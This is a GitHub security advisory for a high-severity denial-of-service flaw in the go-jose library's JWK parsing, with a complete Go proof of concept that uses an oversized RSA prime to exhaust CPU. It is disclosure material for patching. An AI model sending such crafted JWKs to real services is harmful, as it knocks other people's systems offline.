---
id: "ghsa-mgcc-cww5-fp2q"
title: "GHSA-mgcc-cww5-fp2q: Go JOSE: DoS when parsing JWKs that contain RSA keys"
aliases:
  - "GHSA-mgcc-cww5-fp2q"
  - "CVE-2026-116587"
order: 79738972
ghsa:
  id: "GHSA-mgcc-cww5-fp2q"
  severity: "HIGH"
  published: "2026-10-27T19:01:30Z"
  modified: "2026-10-27T19:01:30Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/go-jose/go-jose/v4"
    - "github.com/go-jose/go-jose/v3"
  cwes:
    - "CWE-407"
    - "CWE-770"
---

# GHSA-mgcc-cww5-fp2q: Go JOSE: DoS when parsing JWKs that contain RSA keys

| Field | Value |
| --- | --- |
| Advisory | GHSA-mgcc-cww5-fp2q |
| Aliases | CVE-2026-116587 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-407](https://cwe.mitre.org/data/definitions/407.html), [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-10-27T19:01:30Z |
| Modified | 2026-10-27T19:01:30Z |
| Reviewed by GitHub | 2026-10-27T19:01:30Z |
| Published by NVD | 2026-10-26T22:16:55Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/go-jose/go-jose/v4 | introduced 0, fixed 4.1.6 | \<= 4.1.5 |
| Go | github.com/go-jose/go-jose/v3 | introduced 0, last_affected 3.0.5 |  |

## Details

##### Summary

A crafted RSA key inside a JWK can cause operations that parse JWKs to consume excess CPU.

##### Details

go-jose does not check for bounds on RSA modulus and primes before validating them. Values are passed directly to `crypto/rsa.PrivateKey.Validate()`. On Go 1.24+, this takes cubic time complexity with respect to the RSA modulus and primes. This allows an attacker to supply a crafted JWK to consume excessive CPU.

https://github.com/go-jose/go-jose/blob/5b371aecfcf7aabe06068d67da4344591ecddc76/jwk.go#L655-L700

##### Proof of concept

No special configuration of go-jose is required to reproduce this vulnerability.

```go
package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math/big"
	"time"

	"github.com/go-jose/go-jose/v4"
)

func main() {
	// The RSA parameters can be complete junk. The CPU cost is in validating them.
	primeBits := 16384
	p := new(big.Int).Lsh(big.NewInt(1), uint(primeBits-1))
	p.SetBit(p, 0, 1)
	n := new(big.Int).Lsh(big.NewInt(1), 2048)
	e := big.NewInt(65537)
	d := big.NewInt(3)
	q := big.NewInt(3)

	jwk := map[string]string{
		"kty": "RSA",
		"n":   base64.RawURLEncoding.EncodeToString(n.Bytes()),
		"e":   base64.RawURLEncoding.EncodeToString(e.Bytes()),
		"d":   base64.RawURLEncoding.EncodeToString(d.Bytes()),
		"p":   base64.RawURLEncoding.EncodeToString(p.Bytes()),
		"q":   base64.RawURLEncoding.EncodeToString(q.Bytes()),
	}

	protected := map[string]any{
		"alg": "RS256",
		"jwk": jwk,
	}
	protJSON, _ := json.Marshal(protected)

	jws := map[string]string{
		"protected": base64.RawURLEncoding.EncodeToString(protJSON),
		"payload":   base64.RawURLEncoding.EncodeToString([]byte(`{}`)),
		"signature": base64.RawURLEncoding.EncodeToString([]byte("not-a-real-signature")),
	}
	jwsJSON, _ := json.Marshal(jws)

	start := time.Now()
	_, err := jose.ParseSigned(string(jwsJSON), []jose.SignatureAlgorithm{jose.RS256})
	elapsed := time.Since(start)

	fmt.Printf("prime bits: %d\n", primeBits)
	fmt.Printf("parse time: %s\n", elapsed)
	fmt.Printf("parse error: %v\n", err)
}
```

##### Impact

Denial of service vulnerability. Any application that uses go-jose to parse JWKs from untrusted sources is affected and should patch immediately.

##### Credits

Reported by Yuval Saggie and Mor Weinberger (powered by Echo Frontier)

## References

- WEB: <https://github.com/go-jose/go-jose/security/advisories/GHSA-mgcc-cww5-fp2q>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-116587>
- WEB: <https://github.com/go-jose/go-jose/commit/a0111f82742fa92bceec9ede40845e73319e6230>
- PACKAGE: <https://github.com/go-jose/go-jose>
- WEB: <https://github.com/go-jose/go-jose/releases/tag/v4.1.6>
